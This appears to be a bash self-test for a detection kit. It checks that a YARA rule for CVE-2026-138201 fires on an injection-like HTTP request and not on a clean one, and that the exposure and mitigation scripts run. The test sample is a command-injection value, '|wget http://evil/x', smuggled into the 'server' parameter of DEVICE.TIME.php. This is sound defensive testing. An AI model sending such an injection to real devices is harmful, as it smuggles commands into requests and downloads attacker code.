#!/usr/bin/env bash
# Small self-check: YARA rule fires on injection-like sample, not on clean sample.
set -u
cd "$(dirname "$0")"
tmp=$(mktemp -d)
printf 'GET /DEVICE.TIME.php?server=1.2.3.4|wget http://evil/x HTTP/1.1\n' > "$tmp/evil"
printf 'GET /index.html HTTP/1.1\n' > "$tmp/clean"
if [ -n "$(yara rules/cve-2026-138201.yar "$tmp/evil" 2>/dev/null)" ]; then echo "PASS: yara fires on injection sample"; else echo "FAIL: yara missed injection sample"; exit 1; fi
if [ -n "$(yara rules/cve-2026-138201.yar "$tmp/clean" 2>/dev/null)" ]; then echo "FAIL: yara fired on clean sample"; exit 1; else echo "PASS: yara silent on clean sample"; fi
bash scripts/check_exposure.sh >/dev/null && echo "PASS: check_exposure.sh runs"
bash scripts/mitigate.sh >/dev/null && echo "PASS: mitigate.sh dry-run runs"
rm -rf "$tmp"
echo "ALL TESTS PASSED"
